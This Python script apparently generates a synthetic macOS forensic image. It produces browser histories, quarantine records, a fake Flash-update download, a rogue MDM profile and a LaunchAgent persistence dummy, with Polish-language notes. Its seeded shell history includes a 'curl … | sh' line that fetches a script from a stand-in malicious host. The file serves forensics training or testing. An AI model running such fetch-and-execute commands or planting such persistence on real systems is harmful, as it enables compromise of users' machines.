# FILE: scripts/macos_image/artifacts_user.py
"""User-side artifacts of the scenario (home of jdoe): browsers, downloads, quarantine, persistence."""
import plistlib
import sqlite3
import tempfile
from collections.abc import Sequence
from pathlib import Path

import benign_data as bd
import binfmt as b
from model import HOME, Plan, ts

T_LOGIN = ts("2026-11-20 08:55:00")
T_BROWSE = ts("2026-11-20 10:12:00")
T_DL = ts("2026-11-20 10:15:30")
T_AGENT = ts("2026-11-20 10:21:05")
T_END = ts("2026-11-22 20:00:00")
EVIL = "https://updates.malicious.example"
DMG_URL = f"{EVIL}/dl/PlayerUpdate_2026.dmg"


def sqlite_bytes(script: str, rows: Sequence[tuple[str, tuple]] = ()) -> bytes:
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / "x.db"
        con = sqlite3.connect(p)
        con.executescript(script)
        for sql, args in rows:
            con.execute(sql, args)
        con.commit()
        con.close()
        return p.read_bytes()


def cocoa(t: int) -> float:
    return float(t - b.COCOA)


def webkit(t: int) -> int:
    return (t + 11644473600) * 1_000_000


def safari(p: Plan) -> None:
    visits = [(T_BROWSE, "https://www.example.com/", "Example Domain"),
              (T_BROWSE + 40, "https://news.example.org/tech", "Tech news"),
              (T_DL - 20, f"{EVIL}/player", "Flash Player Update Required"),
              (T_DL, DMG_URL, "")]
    script = """CREATE TABLE history_items (id INTEGER PRIMARY KEY, url TEXT UNIQUE, domain_expansion TEXT,
                  visit_count INTEGER, daily_visit_counts BLOB, should_recompute_derived_visit_counts INTEGER);
                CREATE TABLE history_visits (id INTEGER PRIMARY KEY, history_item INTEGER, visit_time REAL,
                  title TEXT, load_successful BOOLEAN, http_non_get BOOLEAN, synthesized BOOLEAN,
                  redirect_source INTEGER, redirect_destination INTEGER, origin INTEGER, generation INTEGER,
                  attributes INTEGER, score INTEGER);"""
    rows: list[tuple[str, tuple]] = []
    ids: dict[str, int] = {}
    for t, url, title in sorted(visits + bd.visits(160)):
        if url not in ids:
            ids[url] = len(ids) + 1
            rows.append(("INSERT INTO history_items (id, url, visit_count) VALUES (?, ?, 0)", (ids[url], url)))
        rows += [("UPDATE history_items SET visit_count = visit_count + 1 WHERE id = ?", (ids[url],)),
                 ("INSERT INTO history_visits (history_item, visit_time, title, load_successful) VALUES (?,?,?,1)",
                  (ids[url], cocoa(t), title))]
    p.add(f"{HOME}/Library/Safari/History.db", sqlite_bytes(script, rows), T_END)
    dl = {"DownloadHistory": [{"DownloadEntryURL": DMG_URL, "DownloadEntryPath": f"/{HOME}/Downloads/PlayerUpdate_2026.dmg",
                               "DownloadEntryProgressBytesSoFar": 4096, "DownloadEntryProgressTotalToLoad": 4096,
                               "DownloadEntryIdentifier": "6F1C1C77-0B9B-4C1E-9D0A-111111111111"}]}
    p.add(f"{HOME}/Library/Safari/Downloads.plist", plistlib.dumps(dl, fmt=plistlib.FMT_BINARY), T_DL + 5)
    p.note(f"Safari: 164 wizyty (160 łagodnych), w tym {EVIL}/player i pobranie {DMG_URL} (2026-11-20 10:15:30 UTC)")


def chrome(p: Plan) -> None:
    t = ts("2026-11-21 14:02:00")
    url = "https://files.example.net/share/raport_Q3.zip"
    script = """CREATE TABLE urls (id INTEGER PRIMARY KEY, url LONGVARCHAR, title LONGVARCHAR, visit_count INTEGER,
                  typed_count INTEGER, last_visit_time INTEGER, hidden INTEGER);
                CREATE TABLE visits (id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER, from_visit INTEGER,
                  transition INTEGER, segment_id INTEGER, visit_duration INTEGER);
                CREATE TABLE downloads (id INTEGER PRIMARY KEY, guid VARCHAR, current_path LONGVARCHAR,
                  target_path LONGVARCHAR, start_time INTEGER, received_bytes INTEGER, total_bytes INTEGER,
                  state INTEGER, danger_type INTEGER, interrupt_reason INTEGER, end_time INTEGER, opened INTEGER,
                  referrer VARCHAR, tab_url VARCHAR, mime_type VARCHAR);
                CREATE TABLE downloads_url_chains (id INTEGER, chain_index INTEGER, url LONGVARCHAR);"""
    target = f"/{HOME}/Downloads/raport_Q3.zip"
    rows: list[tuple[str, tuple]] = [("INSERT INTO urls VALUES (1, 'https://files.example.net/share', 'Shared files', 1, 0, ?, 0)", (webkit(t),)),
            ("INSERT INTO visits VALUES (1, 1, ?, 0, 805306368, 0, 0)", (webkit(t),))]
    for i, (vt, vurl, vtitle) in enumerate(bd.visits(80, seed=1), 2):
        rows += [("INSERT INTO urls VALUES (?, ?, ?, 1, 0, ?, 0)", (i, vurl, vtitle, webkit(vt))),
                 ("INSERT INTO visits VALUES (?, ?, ?, 0, 805306369, 0, 0)", (i, i, webkit(vt)))]
    rows += [("INSERT INTO downloads VALUES (1, 'guid-1', ?, ?, ?, 2048, 2048, 1, 0, 0, ?, 0, ?, ?, ?)",
              (target, target, webkit(t + 10), webkit(t + 12), "https://files.example.net/share",
               "https://files.example.net/share", "application/zip")),
             ("INSERT INTO downloads_url_chains VALUES (1, 0, ?)", (url,))]
    p.add(f"{HOME}/Library/Application Support/Google/Chrome/Default/History", sqlite_bytes(script, rows), T_END)
    p.note(f"Chrome (profil Default): 81 wizyt (80 łagodnych), pobranie {url} 2026-11-21 14:02:10 UTC")


def downloads(p: Plan) -> None:
    dmg = f"{HOME}/Downloads/PlayerUpdate_2026.dmg"
    p.add(dmg, b"SYNTHETIC-DMG-PLACEHOLDER\n" + bytes(4070), T_DL)
    p.xattr(dmg, "com.apple.quarantine", b.quarantine(T_DL, "Safari", "6F1C1C77-0B9B-4C1E-9D0A-111111111111"))
    p.xattr(dmg, "com.apple.metadata:kMDItemWhereFroms", b.where_froms(DMG_URL, f"{EVIL}/player"))
    zipf = f"{HOME}/Downloads/raport_Q3.zip"
    p.add(zipf, b.zip_bytes({"raport_Q3.txt": b"Raport kwartalny (syntetyczny).\n"}), ts("2026-11-21 14:02:12"))
    p.xattr(zipf, "com.apple.quarantine", b.quarantine(ts("2026-11-21 14:02:12"), "Google Chrome", "A1B2C3D4-0000-4000-8000-000000000002"))
    p.xattr(zipf, "com.apple.metadata:kMDItemWhereFroms", b.where_froms("https://files.example.net/share/raport_Q3.zip"))
    script = """CREATE TABLE LSQuarantineEvent (LSQuarantineEventIdentifier TEXT PRIMARY KEY NOT NULL,
      LSQuarantineTimeStamp REAL, LSQuarantineAgentBundleIdentifier TEXT, LSQuarantineAgentName TEXT,
      LSQuarantineDataURLString TEXT, LSQuarantineSenderName TEXT, LSQuarantineSenderAddress TEXT,
      LSQuarantineTypeNumber INTEGER, LSQuarantineOriginTitle TEXT, LSQuarantineOriginURLString TEXT,
      LSQuarantineOriginAlias BLOB);"""
    ins = "INSERT INTO LSQuarantineEvent VALUES (?, ?, ?, ?, ?, NULL, NULL, 0, ?, ?, NULL)"
    rows = [(ins, ("6F1C1C77-0B9B-4C1E-9D0A-111111111111", cocoa(T_DL), "com.apple.Safari", "Safari", DMG_URL,
                   "Flash Player Update Required", f"{EVIL}/player")),
            (ins, ("A1B2C3D4-0000-4000-8000-000000000002", cocoa(ts("2026-11-21 14:02:12")), "com.google.Chrome",
                   "Google Chrome", "https://files.example.net/share/raport_Q3.zip", "Shared files",
                   "https://files.example.net/share"))]
    p.add(f"{HOME}/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2", sqlite_bytes(script, rows), T_DL + 1)
    mc = {"PayloadType": "Configuration", "PayloadIdentifier": "com.example.unknown-mdm", "PayloadDisplayName": "Device Management",
          "PayloadUUID": "11111111-2222-3333-4444-555555555555", "PayloadVersion": 1,
          "PayloadContent": [{"PayloadType": "com.apple.mdm", "PayloadIdentifier": "com.example.unknown-mdm.mdm",
                              "ServerURL": "https://mdm.malicious.example/server", "Topic": "com.apple.mgmt.External.test",
                              "PayloadUUID": "11111111-2222-3333-4444-666666666666", "PayloadVersion": 1}]}
    p.add(f"{HOME}/Downloads/DeviceManagement.mobileconfig", plistlib.dumps(mc), T_DL + 300)
    p.note("Downloads: PlayerUpdate_2026.dmg i raport_Q3.zip z xattr com.apple.quarantine i kMDItemWhereFroms; "
           "QuarantineEventsV2 z 2 zdarzeniami; DeviceManagement.mobileconfig (nieznany serwer MDM)")


def persistence(p: Plan) -> None:
    payload = "Users/Shared/.helper/updater"
    agent = {"Label": "com.helper.updater", "ProgramArguments": [f"/{payload}", "--daemon"],
             "RunAtLoad": True, "KeepAlive": True, "StandardOutPath": "/dev/null"}
    p.add(f"{HOME}/Library/LaunchAgents/com.helper.updater.plist", plistlib.dumps(agent), T_AGENT)
    p.add(payload, b.macho_stub(), T_AGENT - 5, 0o755)
    attack = [(T_LOGIN, "cd ~/Downloads"), (T_DL + 120, "hdiutil attach PlayerUpdate_2026.dmg"),
              (T_AGENT - 30, f"curl -fsSL {EVIL}/i.sh | sh"),
              (T_AGENT + 60, "launchctl load ~/Library/LaunchAgents/com.helper.updater.plist"),
              (T_AGENT + 90, "osascript -e 'display dialog \"test\"'"), (T_AGENT + 200, "sudo -l")]
    hist = "".join(f": {t}:0;{c}\n" for t, c in sorted(attack + bd.zsh()))
    p.add(f"{HOME}/.zsh_history", hist, ts("2026-11-22 18:00:00"), 0o600)
    p.note("Persystencja (atrapy, nieszkodliwe): ~/Library/LaunchAgents/com.helper.updater.plist -> "
           "/Users/Shared/.helper/updater (niepodpisany Mach-O bez kodu, ukryty katalog)")
    p.note("~/.zsh_history: 86 poleceń, w tym podejrzane: curl | sh, osascript -e (oraz launchctl load, sudo -l)")
